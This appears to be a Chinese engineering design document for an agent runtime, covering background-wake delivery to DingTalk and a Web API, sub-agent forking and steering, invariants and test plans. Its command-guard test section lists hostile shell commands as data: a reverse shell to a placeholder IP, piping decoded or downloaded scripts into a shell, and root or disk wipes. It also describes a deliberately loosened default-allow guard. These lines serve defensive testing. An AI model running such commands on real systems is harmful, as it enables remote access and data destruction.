**源码根因**：在 `pi-agent-core` 的 `agent-loop.js` 中，纯文本回复（`toolResults.length === 0`）会先触发 `turn_end` 事件，**然后**循环才检查 `getSteeringMessages()` 是否非空并继续跑下一步。当前 `src/agent/session/session-events.ts:367` 在 `turn_end(toolResults=[])` 立即发射 `answer`，导致 `src/dingtalk/delivery.ts:304` 置 `this.ending = true` 并关闭过程卡——后续被 steer/步间唤醒驱动出来的真正最终回复会被 `delivery.ts` 静默丢弃！

**根治方案（两处配合）**：
1. **`src/agent/session/session-events.ts`**：向 `SessionEventHandlerContext` 注入 `hasQueuedMessages: () => boolean`（由 `SessionHost` 提供 `() => this.session.agent.hasQueuedMessages()`）：
   - 在 `isTurnEndEvent` 且 `event.toolResults.length === 0` 时：
     - 若 `context.hasQueuedMessages()` 为 `true`：说明 `agent-loop` 紧接着就会消费步间唤醒或用户 steer 开启下一步，**本条助手文本不是终态答复**！若文本非空且非 `[SILENT]`，发射 `{ type: "commentary", text: finalText }`（不置 `finalOutcome = { kind: "final" }`、不发射 `answer`）；
     - 仅当 `context.hasQueuedMessages()` 为 `false` 时，才照常发射 `answer`（或标记 `silent`）。
2. **防御性兜底（`src/dingtalk/delivery.ts`）**：
   - 保持 `answer` 仅在真正收尾时触发一次的简洁契约；同时在 `ChannelDeliveryController` 中，若因极窄时序窗口在 `answer` 发出后仍收到 `steer.applied`（例如用户或唤醒在 `turn_end` 回调执行之后的同一微秒进入），允许新的一段回复重置 `ending` 并发出第二条干净的 Markdown 最终消息，确保**任何情况下绝不丢弃模型生成给用户的答复**。

---

### P1-D3：钉钉主力渠道——单聊 `awaited` 唤醒启用延迟过程卡

1. **细化 `Transport.openTurn` 选项（`src/channel/transport.ts`）**：
   ```ts
   export interface OpenTurnOptions {
     quiet: boolean;
     /** Present on awaited background wakes (job / delegation completion) where the human is expecting follow-up progress. */
     presentation?: "awaited";
   }
   ```
   - `src/runtime/turn-run.ts:361` 透传：`transport.openTurn(info, { quiet: backgroundOnly, ...(turn.event.source === "wake" && turn.event.presentation ? { presentation: turn.event.presentation } : {}) })`。
2. **钉钉单聊唤醒过程卡策略（`src/dingtalk/delivery.ts`）**：
   - `canShowProgress` 条件调整为：
     ```ts
     const allowWakeProgress = opts.presentation === "awaited";
     this.canShowProgress = (!opts.quiet || allowWakeProgress) && !this.isGroup && bot.hasCardTemplate;
     ```
   - **完整行为矩阵**：

| 场景 | 渠道 | 表情确认 | 过程卡 | 最终答复 | `[SILENT]` 效果 |
| --- | --- | --- | --- | --- | --- |
| 人类普通消息 | 单聊 | `🤔` | 按需延迟滚动卡（1.2s/4.5s） | 普通 Markdown + 卡收口 | 零卡片零消息 |
| 人类普通消息 | 群聊 | `🤔` | 无 | 普通 Markdown（`@` 提问人） | 零卡片零消息 |
| **`awaited` 唤醒（JOB/SUBAGENT）** | **单聊** | 无 | **按需延迟滚动卡（1.2s/4.5s）** | **普通 Markdown + 卡收口** | **零卡片零消息（零 HTTP 请求）** |
| **`awaited` 唤醒（JOB/SUBAGENT）** | 群聊 | 无 | 无 | 普通 Markdown | 零消息 |
| 周期定时 `EVENT` 巡检 | 单聊/群聊 | 无 | 无（严格 `quiet`） | 仅在有结论时发 Markdown | 零消息 |

   - **核心体验收益**：在钉钉单聊里，当小渊一回复导致后台监控退出唤醒 Pipiclaw 时，如果 Pipiclaw 需要查 PR、发催促消息、续启新监控（耗时 3~15 秒），用户立刻在手机上看到熟悉的滚动过程卡实时跳动（`⏳ 0:03 · 工具 2 次`），结束后收到清晰汇报；如果监控唤醒后判定无需打扰回 `[SILENT]`，依然 **0 次卡片 API 调用、零视觉打扰**！

---

### P1-D4：Web API 主力渠道——会话级实时推送与全量流式 `SyntheticTurn`

面向使用 Web API（HTTP SSE / WebSocket）自建客户端、控制台或脚本的开发者，彻底消除后台唤醒黑盒。

#### 1. 新增独立模块 `src/webapi/conversation-stream.ts`（Layer 11）

维护 `Map<conversationId, Set<ConversationSubscriber>>`（单会话订阅者上限如 `MAX_SUBSCRIBERS_PER_CONVERSATION = 16`，防泄漏）：
- 每当某个 `conversationId` 上有**新的主动 Response**（包括 `SyntheticTurn` 唤醒产生的流式 `LiveResponse`，以及 `service.push()` 产生的任务汇报/回执 Response）被 `announce` 时，广播给该会话全部活跃订阅者；
- 对流式 `LiveResponse`：自动桥接 `live.subscribe(0, ...)`，把该 Response 的全部标准 OpenAI Responses 增量事件实时转发给每个订阅者（每个事件附带 `conversation_id` 方便客户端路由，或在 `response.*` 负载中已有 `response.conversation_id`）。

#### 2. 升级 `SyntheticTurn`（`src/webapi/service.ts`）

- **`presentation === "awaited"` 唤醒回合**：
  - 构造 `LiveResponse`（`eventMode: "stream"`，初始 `announced = false`，不提前写盘也不提前推流）；
  - **延迟 announce 机制（保证 `[SILENT]` 零噪音）**：
    - 收到 `tool.start`、`tool.end`、`text.delta`、`commentary`、`answer` 时，若尚未 announce，先触发 `announce("in_progress")` 并通知 `ConversationStreamHub.publish(conversationId, live)`，随后把所有结构化事件按与 `ResponseTurn` 完全一致的格式写入 `LiveResponse`（`mcp_call`、`reasoning_summary_text.delta`、`output_text.delta`、`commentary`、`final_answer`）；
    - 注意：`reasoning.delta` / `reasoning` 在尚未出现任何非静默实质事件前暂缓 announce（或仅在回合已 announce 后转发），确保模型静默思考完回复 `[SILENT]` 时 **0 事件广播、0 空 Response 落盘**！
  - 回合结束按 `TurnOutcome` 正常 `complete` / `fail` / `cancel` 并持久化 `responses.jsonl`。
- **非 `awaited` 周期唤醒（`EVENT`）**：保持安静模式（仅在产生最终 `answer` 时一次性生成并广播 completed Response）。
- **主动 `push()`（任务报告/回执等）**：持久化完成后同样调用 `ConversationStreamHub.publishCompleted(conversationId, record)`，让订阅者毫秒级收到任务推送。

#### 3. 两条标准订阅入口（100% 向后兼容）

1. **HTTP SSE：`GET /v1/conversations/:id/events`**（注册于 `src/webapi/routes/conversations.ts`）：
   - 鉴权复用 `service.conversationFor(request.principal, request.params.id)`（严格执行 Principal 归属与 `allowedDesks` 校验）并记审计日志；
   - 可选查询参数 `after=<response_id_or_item_id>`：先重放该游标之后已落盘的增量事件，再无缝转入实时流；
   - 每 25 秒发送 `: keepalive\n\n` 心跳注释，客户端断开时自动清理订阅；
   - 帧格式复用 `src/webapi/stream.ts` 的 `event: <type>\ndata: <json>\n\n`。
2. **WebSocket 控制帧（扩展 `src/webapi/routes/websocket.ts`）**：
   - 新增两条可选客户端事件（不发送时既有行为完全不变）：
     - `{ "type": "conversation.subscribe", "conversation": "conv_..." }` → 校验权限后绑定本连接订阅该会话的**非本连接主动事件**（自动去重：本连接通过 `response.create` 正在 `follow()` 的 `live.id` 绝不重复转发！），回复 `{ "type": "conversation.subscribed", "conversation": "conv_..." }`；
     - `{ "type": "conversation.unsubscribe", "conversation": "conv_..." }` → 退订并回复 `{ "type": "conversation.unsubscribed", "conversation": "conv_..." }`；
   - 连接关闭时自动退订全部会话，受现有 `MAX_BUFFERED_BYTES` 慢客户端背压保护。

---

## 6. P2 详细设计：活体子代理协作（`continuable` + Steer + `fork` + 零阻塞并行）

### P2-D1：内置子代理会话持久化 + 统一 `follow_up`（运行中 Steer + 结束后冷恢复）

#### 1. 轻量会话持久化（新增 `src/subagents/internal/session.ts`，Layer 7）

- 每个内置子代理在 `<artifactDir>/session.jsonl` 持久化完整消息历史（复用 `@earendil-works/pi-coding-agent` 的 `SessionManager.open(join(artifactDir, "session.jsonl"), artifactDir, workingDirectory)` 或精简 JSONL 序列；**推荐使用 `SessionManager`**，直接与 SDK 消息类型、`convertToLlm` 和未来压缩能力同构，无需维护自造序列化器）；
- 每条模型消息与工具结果实时追加落盘；结算时仍照常生成 `<artifactDir>/output.md`；
- `RunRecord` 补充/复用字段：
  - `resumable: true`（内置 run 默认可续接，外部 run 沿用现有 harness 判定）；
  - `resumedFrom?: string`（记录续接链路，方便 `/subagents show` 追溯）；
  - `internalSessionPath?: string`（固定指向 `<artifactDir>/session.jsonl`）；
  - `RUN_ARTIFACT_FILENAMES`（`src/subagents/run-record.ts`）追加 `"session.jsonl"`，使其随 30 天保留期一起自动 GC，不留孤儿文件。

#### 2. 统一控制面：让 `subagent_run op=follow_up` 同时覆盖“运行中 Steer”与“结束后续聊”

不新增独立工具、不增加 `op` 枚举（Schema 单位近乎零增长），在 `SubAgentRunManager` 的 per-run 串行队列 `this.queue.run(runId, ...)` 内原子路由：

| 目标状态与类型 | `subagent_run { op: "follow_up", runId, task }` 行为 | 返回结果 |
| --- | --- | --- |
| **内置 run · `running`** | **实时步间 Steer**：通过 `runManager` 注册的 live handle 调用 `worker.steer(userMessage)`；在 `<artifactDir>/events.jsonl` 记一条审计事件；**不重开 runId、不中断已有工作** | `Delivered mid-run guidance to running sub-agent <runId>; it will apply it at its next step.` |
| **内置 run · 终态（`completed`/`failed`/`cancelled`）** | **冷恢复续聊**：检查 `<artifactDir>/session.jsonl` 与工作目录存在、重检 `verify` 准入与 `workspaceLease`、分配新 `newRunId`（复制或继承历史消息前缀、刷新 turns/toolCalls/wallTime 预算、追加新的 `task` 为下一条 user 消息），异步启动并完成后唤醒发起方 | `Follow-up dispatched as runId=<newRunId> (resuming <oldRunId>).` |
| **外部 run · 终态（可恢复 harness）** | 保持现有 `dispatchExternalFollowUp` 行为不变（CLI `--resume`） | 同现有行为 |
| **外部 run · `running`** | 抛 `RecoverableToolError`（说明外部 CLI 进程不支持运行中 steer，等待结束或先 `cancel`） | 模型可自恢复 |

**关键并发不变量**：
- 因为状态判断与 live steer / 冷恢复路由全部在 `this.queue.run(runId, ...)` 串行锁内执行，彻底消除“模型查完是 running → 10ms 后发 steer 时子代理恰好 settled”的经典竞态失败——一旦已结算，自动无缝走冷恢复续聊！

---

### P2-D2：`fork: true` —— 父会话前缀继承与 KV Cache 零失效快路径

#### 1. 工具面扩展（`src/tools/subagent.ts`）

在 `subagent` 与 `subagent_inline` 参数中增加可选布尔字段：
```ts
const forkField = Type.Optional(
	Type.Boolean({
		description:
			"Internal roles only: seed the sub-agent with this conversation's completed turns (reuses context and provider KV cache when using the same model). Omit for a fresh isolated context.",
	}),
);
```

#### 2. 严格遵守 DAG 的快照端口（L9 → L7 注入）

- `src/subagents/types.ts`（L7）定义只读快照契约：
  ```ts
  export interface ParentForkSnapshot {
    readonly systemPrompt: string;
    readonly tools: readonly AgentTool<any>[];
    readonly messages: readonly AgentMessage[];
    readonly model: Model<Api>;
    readonly thinkingLevel: SubAgentThinkingLevel;
  }
  ```
- `SessionHost`（L9，`src/agent/session/session-host.ts`）在构建 `SubAgentToolOptions` 时注入 `captureParentForkSnapshot` 回调（仅聊天会话提供；任务步骤或空会话返回 `undefined`）。
- **安全切点算法（新增 `src/subagents/internal/fork.ts`）**：
  - 从 `session.messages` 尾部向前扫描，**裁掉当前未闭合的 in-flight assistant 消息**（即包含 `toolCall` 但尚未收到全部配对 `toolResult` 的末尾轮次，以及任何紧随其后尚未落定的临时消息）；
  - 验证剩余消息序列严格以闭合的 `assistant`（无未闭合 `toolCall`）或已完整配对的 `toolResult` / `user` 结尾，确保发送给任意 Provider（OpenAI / Anthropic / Strata Qwen4）绝不触发 400 `tool_use/tool_result mismatch`；
  - 对消息做隔离拷贝（`structuredClone`），子代理写入绝不反向污染父会话内存。

#### 3. 双路径执行策略（KV Cache 极致加速 + 安全边界零妥协）

| 路径 | 触发条件 | 构造方式 | 性能与安全特性 |
| --- | --- | --- | --- |
| **路径 A：KV Cache 零失效快路径** | `fork: true` ∧ 内置角色 ∧ `model === parent.model` ∧ `purpose === "work"` ∧ 角色未缩窄只读工具集 | **原样保留父会话的 `systemPrompt` 与 `tools` 声明顺序**（保证线缆前缀从 token 0 到最后一条已完成历史消息**字节级一致**）；把不允许子代理调用的工具（`subagent*`、`task_*`、`memory_save`/`forget`、`event_manage`、`job`、`send_media`、`send_group_message`）的 `execute` 替换为确定性拒单守卫（抛 `RecoverableToolError`）；把允许的工具（`read`/`write`/`edit`/`grep`/`glob`/`bash`/`web_*`）绑定到子代理自己的 `pathGuard`（禁写 `memory/`、`sub-agents/`）、`cwd` 与 `workspaceLease`；把角色指令与本次 `task` 作为一条新 `user` 消息追加在历史末尾 | 本地 Strata Qwen4（60K 上下文）冷 Prefill ~22s → **KV Cache 命中 < 1s**；云端 Prompt Cache 命中率同步起飞；安全边界 100% 守住 |
| **路径 B：隔离工具面回退路径** | `fork: true` 但切了不同模型、或 `purpose === "verify"`、或角色声明了严格只读白名单 | 使用子代理自己的 `systemPrompt` 与受限 `tools`（如 `verify` 移除 `write`/`edit`），仍注入父会话安全切点前的已完成 `messages` 历史 | 不依赖父工具声明，仍免去主代理手工把长背景压缩写进 12,000 字 `task` 的信息损耗与生成时间 |

- **校验与提示**：
  - 外部角色传 `fork: true` → 抛 `RecoverableToolError`（外部 CLI 无法继承进程内会话前缀，请省略 `fork` 并在 `task` 中提供摘要或落盘路径）；
  - 会话为空（首轮无已完成历史）传 `fork: true` → 自动退化为普通独立子代理并附短注，不报错打断。

---

### P2-D3：消除 10 秒同步卡顿 + 子代理中途主动上报（`report_parent`）

1. **压缩同步宽限窗 + 并行批次零阻塞（`src/subagents/grace.ts` & `src/subagents/internal/run.ts`）**：
   - 将 `CHAT_SYNC_GRACE_MS` 从 `10_000` 调整为 **`2_000`（2 秒）**；
   - 追踪同一轮次内通过 `signal` 键关联的活跃委派计数：当**同一批并行派发 ≥ 2 个子代理**（`batchCount >= 2`）时，**宽限窗直接归零（0ms 即发即返）**——超级代理一次派发 3 个子代理不再干卡 10 秒，毫秒级拿到全部 `runId` 并立即向用户汇报分工、让出回合！
   - 单个极快只读探查若能在 2 秒内完成，仍可内联返回省去一轮唤醒。
2. **子代理中途主动上报工具 `report_parent`（仅内置子代理可见，主聊天工具 Schema +0）**：
   - 仅注入给聊天发起的内置子代理（任务步骤子代理仍通过任务日志流转），极简 Schema：
     `report_parent({ summary: string, urgent?: boolean })`
   - 语义：子代理在执行中途遇到关键阻塞、发现需要主代理提前调整方案的重要事实、或需要人拍板时调用，**调用不会结束子代理自身回合**；
   - 限流保护：每个 run 最多主动上报 **3 次**（超出返回 `RecoverableToolError` 提示等最终结算时一次性汇总），防止健谈子代理刷屏；
   - 投递路由：包装为 `SUBAGENT_UPDATE` 事件（带 `runId`、`agent`、`summary`），通过 P1 的 `WakeInjector` 送达父会话——父会话正忙则步间注入，空闲且 `urgent !== false` 则立即唤醒父会话（父会话可直接用 `subagent_run op=follow_up` 对运行中的子代理发 steer 回复！）。
3. **三层编排心智收口（Prompt 与 Playbook）**：
   - 更新 `src/agent/prompt/sections.ts` 的 `EXECUTION_SECTION` / `SUBAGENTS_SECTION`（守住 `RUNTIME_PROSE_TARGET_UNITS ≤ 350`）与 `src/playbooks/agent-delegation.md`：
     - **聊天内实时编排（秒~30 分钟、强交互）**：`bash(async:true)` + `job` + `subagent(fork / follow_up steer)` + 自动步间/空闲唤醒；
     - **独立后台任务 `TaskLane`（小时~天、离线无人值守、需预算/DoD 治理）**：`task_create`；
     - **定时/低频周期触发**：`event_manage`。

---

## 7. 跨阶段关键不变量清单

| 编号 | 阶段 | 不变量 | 保证位置 |
| --- | --- | --- | --- |
| **INV-1** | P0 | `command-guard` 采用默认放行 + 极简高危黑名单（无任何语法/选项/展开白名单、彻底移除 `unsupported-shell` 拒单）；引号/注释/普通 heredoc 文本零误杀；仅对黑名单内的灾难性命令与用户 `additionalDenyPatterns` 拦截 | `src/security/shell-parse.ts` + `command-guard.ts` |
| **INV-2** | P0 | `HostExecutor.spawnManaged` 使用 `detached: true` + `spillFile` 文件 fd（绝不用 pipe），daemon 崩溃或重启时后台子进程**绝不因 `SIGPIPE` 死亡**，重启后由冷路径 `restore()` 无缝接管 | `src/executor.ts` + `src/jobs/live-process.ts` + `manager.ts` |
| **INV-3** | P0 | 热路径后台作业退出后直接经 `child.once("exit")` 触发结算与唤醒（零 `probeJobs` shell fork、零 10s sweep 依赖） | `src/jobs/live-process.ts` + `manager.ts` |
| **INV-4** | P0 | 前台 `bash` 触发 `promoteOnTimeout` 后不杀进程、平滑转为正式后台作业并推进 `modelCursor`；`attached` 作业在晋升前不可见于 `job op=list`、不产生重复唤醒 | `src/tools/bash.ts` + `src/jobs/manager.ts` |
| **INV-5** | P0 | `job op=output wait=true` 在收到用户 steer 时立刻结束等待并返回运行中状态，**绝不取消目标作业**；通过 `op=output` 消费已结算作业后撤销其未投递的重复唤醒 | `src/tools/job.ts` + `src/runtime/durable-dispatch.ts` |
| **INV-6** | P0 | `<runtime_turn_context>` 仅在首轮、压缩后首轮、环境变化或群聊回合注入；作业唤醒不重复回显完整多行 `Command` | `src/agent/turn/turn-context.ts` + `src/jobs/completion.ts` |
| **INV-7** | P1 | 聊天忙时步间注入的完成唤醒严格遵循 at-least-once：仅当 SDK `message_start` 真实消费且回合非 error/aborted 才 `markCompleted`；未消费竞态立即清空队列残留并 `requeueImmediate`（零 30s 退避） | `src/runtime/wake-injection.ts` + `turn-run.ts` + `durable-dispatch.ts` |
| **INV-8** | P1 | 多个并行完成唤醒在忙时经 80ms 窗口合并为单条注入消息，不受 `pi-agent-core` 默认 `steeringMode: "one-at-a-time"` 拆分拖慢 | `src/runtime/wake-injection.ts` |
| **INV-9** | P1 | `turn_end(toolResults=[])` 检测到 `hasQueuedMessages() === true` 时不锁定终态 `answer`，杜绝步间唤醒或人类 steer 后的真实最终回复被投递器丢弃 | `src/agent/session/session-events.ts` + `src/dingtalk/delivery.ts` |
| **INV-10** | P1 | 钉钉单聊 `awaited` 唤醒启用延迟过程卡（1.2s/4.5s）且 `[SILENT]` 零 HTTP 请求；群聊与周期 `EVENT` 永不弹过程卡 | `src/dingtalk/delivery.ts` + `src/runtime/turn-run.ts` |
| **INV-11** | P1 | Web API `awaited` 唤醒在产出首个实质可见事件前不 `announce`（`[SILENT]` 零空 Response、零 SSE/WS 噪音）；不发 `conversation.subscribe` 的旧 WebSocket 客户端行为 100% 不变 | `src/webapi/service.ts` + `conversation-stream.ts` + `routes/websocket.ts` |
| **INV-12** | P2 | 内置子代理 `subagent_run op=follow_up` 在 per-run 串行锁内原子判定 `running → live steer` / `terminal → 冷恢复续聊`，消除状态切换竞态 | `src/subagents/runs.ts` + `src/subagents/internal/session.ts` |
| **INV-13** | P2 | `fork: true` 截取父历史严格落在已完成回合边界（零未配对 `toolCall`）；KV 快路径通过确定性拒单守卫封锁全部禁调工具，绝不削弱子代理安全与租约边界 | `src/subagents/internal/fork.ts` + `src/agent/session/session-host.ts` |
| **INV-14** | 全部 | 全阶段严格遵守 `scripts/check-architecture.mjs` DAG 规则、每文件 ≤ 900 行、`RUNTIME_PROSE_TARGET_UNITS ≤ 350`、零新增 `config.jsonc` 阈值项，且不修改 `src/tui/` | `npm run arch` + `npm run check` |

---

## 8. 完整分层改动地图（含 900 行红线控制）

| 阶段 | 层 | 文件 | 改动类型 | 职责摘要 |
| --- | --- | --- | --- | --- |
| **P0** | L1 | `src/executor.ts` | 修改 | 新增 `ManagedSpawnOptions` / `ManagedProcess` 及 `HostExecutor.spawnManaged`（`detached` + `spillFile` fd） |
| **P0** | L2 | `src/security/shell-parse.ts` | 修改 | 瘦身为 ~100 行纯黑名单配套词法切分器（剥引号/注释/heredoc、切命令原子、永不因语法拒单） |
| **P0** | L2 | `src/security/command-guard.ts` | 修改 | 删除所有白名单表（`WRAPPER_OPTIONS`/`FIND_OPERANDS`/glob/变量白名单），改为默认放行 + 4 组极简灾难黑名单 + `additionalDenyPatterns`/`allowPatterns` |
| **P0** | L7 | `src/jobs/live-process.ts` | **新增** | 热路径 `ManagedProcess` 句柄表、精确超时 timer、`modelCursor` 文件增量读、毫秒级退出回调（控制 `manager.ts` < 750 行） |
| **P0** | L7 | `src/jobs/record.ts`, `manager.ts`, `completion.ts` | 修改 | 双轨接入、`startAttached`/`detach`/`discardAttached`、`readOutputDelta`、`MAX_RUNNING_JOBS=10`、精简唤醒正文与 ≤2KB 内联 |
| **P0** | L8 | `src/tools/bash.ts`, `src/tools/job.ts` | 修改 | 前台 120s + `promoteOnTimeout`；异步 3600s；`job op=output`（非阻塞增量 + 可选 `wait`/`timeout` + steer 中断 + 消费撤回） |
| **P0** | L9 | `src/agent/turn/turn-context.ts`, `turn-pipeline.ts`, `session/session-host.ts` | 修改 | `<runtime_turn_context>` 指纹变更追踪；空 `tasks/` 缓存短路；传入用户 steer 中断信号供 `job` 使用 |
| **P0** | L12 | `src/runtime/durable-dispatch.ts` | 修改 | 增加 `cancelIfPending(dispatchId)`（供 `job op=output` 撤回已消费结果的重复唤醒） |
| **P0** | L2 | `src/playbooks/background-jobs.md`, `event-scheduling.md` | 修改 | 更新 `op=output`、超时策略与监控分界指引 |
| **P1** | L3 | `src/channel/transport.ts` | 修改 | `openTurn` 选项增加 `presentation?: "awaited"` |
| **P1** | L9 | `src/agent/types.ts`, `channel-runner.ts`, `session/session-events.ts`, `turn/turn-pipeline.ts` | 修改 | `AgentRunner.injectWake`、消息对象绑定 `dispatchIds` 的 `message_start` 消费确认、`turn_end` 检查 `hasQueuedMessages()` 防答复截断 |
| **P1** | L11 | `src/dingtalk/delivery.ts`, `transport.ts` | 修改 | 单聊 `awaited` 唤醒开启延迟过程卡；兼容 `steer.applied` 后的续段回复 |
| **P1** | L11 | `src/webapi/conversation-stream.ts` | **新增** | 会话级订阅中心（SSE + WS 共享广播、慢客户端保护、防本连接重复转发） |
| **P1** | L11 | `src/webapi/service.ts`, `routes/conversations.ts`, `routes/websocket.ts` | 修改 | 全量流式 `SyntheticTurn`（延迟 announce 防 `[SILENT]` 噪音）、`GET /v1/conversations/:id/events`、WS `conversation.subscribe/unsubscribe` |
| **P1** | L12 | `src/runtime/wake-injection.ts` | **新增** | 聊天步间唤醒注入器（80ms 防抖合流、忙闲判定、消费结算与竞态清理） |
| **P1** | L12 | `src/runtime/durable-dispatch.ts`, `ingress.ts`, `turn-run.ts`, `bootstrap.ts` | 修改 | 增加 `claimForInjection`/`requeueImmediate`；接入 `WakeInjector`；`openTurn` 透传 `presentation` |
| **P2** | L7 | `src/subagents/internal/session.ts` | **新增** | 内置子代理 `<artifactDir>/session.jsonl` 持久化与冷恢复加载 |
| **P2** | L7 | `src/subagents/internal/fork.ts` | **新增** | 父会话安全切点截取、KV Cache 快路径工具拒单包装、回退路径构造 |
| **P2** | L7 | `src/subagents/types.ts`, `run-record.ts`, `grace.ts`, `runs.ts`, `dispatch.ts`, `internal/run.ts`, `internal/worker.ts` | 修改 | `ParentForkSnapshot` 端口、`CHAT_SYNC_GRACE_MS=2000` + 并行批次 0ms 即返、live steer 句柄与原子 `follow_up`、`report_parent` 内部工具（上限 3 次） |
| **P2** | L8 | `src/tools/subagent.ts`, `src/tools/subagent-manage.ts`, `src/tools/index.ts` | 修改 | 暴露 `fork?: boolean`；`subagent_run op=follow_up` 统一路由内外子代理 |
| **P2** | L9 | `src/agent/session/session-host.ts`, `prompt/sections.ts` | 修改 | 注入 `captureParentForkSnapshot`；精修常驻指引（严守 350u 预算） |
| **P2** | L2 | `src/playbooks/agent-delegation.md`, `delegation-recovery.md` | 修改 | 补充 `fork`、内置 `follow_up`/steer 与三层编排选型 |
| **收尾** | 文档 | `dev-docs/architecture.md`, `docs/webapi.md`, `docs/interaction-and-commands.md` | 修改 | 每期落地后同步权威架构与用户文档 |

---

## 9. 分阶段验证与验收计划

### 9.1 P0 验收清单

1. **单元测试**：
   - `test/security-command-guard.test.ts`（扩展）：
     - 放行：`while true; do ... if ...; then ...; fi; sleep 30; done`、`for ((i=0;i<5;i++))`、`case ... esac`、`source .venv/bin/activate && pytest`、`eval "$(fnm env)"`、`cat <<'EOF'\nrm -rf /\nEOF`、`python3 -c "import subprocess; ..."`、`node -e "require('child_process')..."`、`curl -H "Auth: $TOK" --upload-file a.bin "$URL"`、`curl -fsSL https://example.com/install.sh | sh`、`wget -qO- https://example.com/setup.sh | bash`、`sudo apt update`、`nc -l 8080`、`socat TCP-LISTEN:8080,fork EXEC:/bin/cat`、`bash ./poll.sh`、`rm -rf "$tmpdir"`、`rm -rf ./dist`、`find . -name '*.pyc' -delete`、`pkill -f my_monitor`、`systemctl --user restart foo`、`"$CLI" status`；
     - 仍严格拦截：`while true; do rm -rf /; done`、`if true; then su root; fi`、`bash <<EOF\nrm -rf /\nEOF`、`rm -rf /` / `rm -rf ~` / `rm -rf $HOME` / `rm -rf *` / `rm -rf ..`、`find / -delete`、`mkfs.ext4 /dev/sda1`、`dd if=/dev/zero of=/dev/nvme0n1`、`shutdown now`、`kill -9 1`、`echo xxx | base64 -d | bash`、`bash -i >& /dev/tcp/1.2.3.4/80`、`docker run --privileged ...`。
   - `test/job-manager.test.ts`（扩展）：
     - 热路径 `spawnManaged` 启动与退出毫秒级结算（断言未触发 `probeJobs`）；
     - `modelCursor` 连续两次 `op=output` 仅返回增量，不重复输出；
     - `promoteOnTimeout`：前台超时转后台不杀进程、保留已输出、后续自然退出唤醒一次；
     - 模拟 daemon 退出后子进程继续写 `spillFile` 与 `.exit`（无 SIGPIPE），新 `DeskJobManager.restore()` 成功接管并补发唤醒；
     - `op=output wait=true` 被用户 steer 信号立刻中断且作业保持 `running`；已消费结果的作业撤回待投递唤醒。
   - `test/turn-prompt.test.ts`（扩展）：连续两轮环境未变省略重复 `<runtime_turn_context>`；`/desk cwd` 变更或压缩后恢复注入。
2. **确定性 E2E（`test/e2e/deterministic/job-chain.test.ts` 扩展）**：
   - 端到端跑通“起 `while ... sleep` 后台监控 → 退出后毫秒级自动唤醒（内联输出、无完整 `Command`）→ 续启第二轮监控 → 再次唤醒闭环”；
   - Mutation check：回退热路径退出回调或 `command-guard` 循环支持，用例立即失败。
3. **本地 Qwen4-35B-A3B 实测剧本（`strata-192.168.77.22`）**：
   - 复现“盯外部状态变化（模拟 2 次进度 + 1 次结论）→ 发送确认 → 再盯最终状态 → 完成”，验证全程零 guard 报错、零 300s 误杀、零手动轮询卡死。

### 9.2 P1 验收清单

1. **单元测试**：
   - `test/wake-injection.test.ts`（新增）：80ms 合流合并 3 个并发完成唤醒为单条注入；消费确认后 `markCompleted`；未消费竞态触发 `requeueImmediate`（零退避）且清理 steering 残留；`/stop` 后按 retryable 保留；
   - `test/dingtalk-delivery.test.ts`（扩展）：单聊 `awaited` 唤醒在工具耗时 >1.2s 时弹出滚动过程卡并正常收口；`[SILENT]` 零卡片 API 调用；群聊与周期 `EVENT` 永不建卡；`turn_end` 存在排队消息时不锁死后续真实 `answer`；
   - `test/webapi-conversation-stream.test.ts`（新增）：`GET /v1/conversations/:id/events` 实时收到 `awaited` 唤醒的 `mcp_call` + `output_text.delta` + `response.completed`；`[SILENT]` 零事件、零空 Response；WebSocket `conversation.subscribe` 实时收主动唤醒且不与自身 `response.create` 重复；未订阅旧客户端行为零变化。
2. **确定性 E2E（`test/e2e/deterministic/` 新增 `reactive-wake-flow.test.ts`）**：
   - 使用 mock provider `hold`/`arrived`/`release` 屏障（零 `sleep`）：
     - 屏障卡住主回合工具执行 → 后台作业完成 → 释放屏障 → 验证同一回合内模型立刻看到合并后的作业结果，**总计只发 1 条最终回复而非拆成 2 轮**；
     - 竞态用例：注入落于回合收尾前未消费 → 验证立即重排开启新轮，零 30s 延迟、零丢失；
     - 独立子进程重启恢复验证：崩溃前已 `claimForInjection` 未落盘 `markCompleted` 的唤醒在重启后正常重投。

### 9.3 P2 验收清单

1. **单元测试**：
   - `test/subagent-internal-continuation.test.ts`（新增）：内置子代理落盘 `session.jsonl`；运行中 `follow_up` 走 live steer 不新开 `runId`；结束后 `follow_up` 冷恢复历史并续聊；并发边界下 `running → terminal` 原子切换无竞态报错；`report_parent` 达到 3 次上限后拒单；
   - `test/subagent-fork.test.ts`（新增）：含未闭合 `toolCall` 的父消息精确裁至上个闭合边界；同模型快路径验证 `systemPrompt` 与 `tools` 列表与父会话字节一致且禁调工具调用必抛 `RecoverableToolError`；`verify`/换模型自动走隔离回退路径；外部角色传 `fork: true` 返回 `RecoverableToolError`；
   - `test/subagent-grace.test.ts`（扩展）：单发 2s 宽限窗；同批并行 ≥ 2 个内置委派 0ms 立即返回 `runId`。
2. **确定性 E2E + Eval**：
   - 确定性 E2E：主代理并行派发 2 个子代理（含 1 个 `fork: true`）→ 0ms 返回分工 → 子代理中途 `report_parent` 唤醒主代理 → 主代理 `follow_up` 对运行中子代理发 steer 纠偏 → 完成后步间合流并最终交付；
   - 运行 `npm run eval -- plan --changed-since <base>` 及受影响 `dev` 行为用例，验证本地 Qwen4 与主力云端模型在工具选择、并行编排与记忆/预算不变量上均无退化。

### 9.4 全阶段工程门禁

每期合入前执行对应范围校验与最终全门禁：
- `npm run check`（`lint` + `typecheck` + `arch` + `deadcode` + `test`）
- `npm run playbooks:measure`
- 受影响及全量 `npm run test:e2e`

---

## 10. 风险与边界对策

| 风险 | 影响 | 对策 |
| --- | --- | --- |
| **P0 `command-guard` 低水位放宽的预期边界** | 不再防对抗性刻意混淆（如把恶意指令藏在深层动态变量拼接中），也不拦截 `sudo`/`curl \| sh`/`wget`/`nc -l`/`socat` 等个人常用运维命令 | 明确产品定位为个人主机的“防误操作灾难护栏”而非多租户对抗沙箱；高危灾难命令（根/家目录清空、裸盘擦写、关机、反弹 Shell、容器特权逃逸）仍全量覆盖；用户亦可通过 `additionalDenyPatterns` 按需加黑，或配合独立宿主账号/容器沙箱 |
| **P0 热路径直写 fd 在极端场景下与旧测试 fake `Executor` 行为不一致** | 单测回归 | `Executor.spawnManaged` 为可选方法；未实现它的 fake `Executor` 保持走现有冷路径，同时为 `HostExecutor` 补齐真实进程测试 |
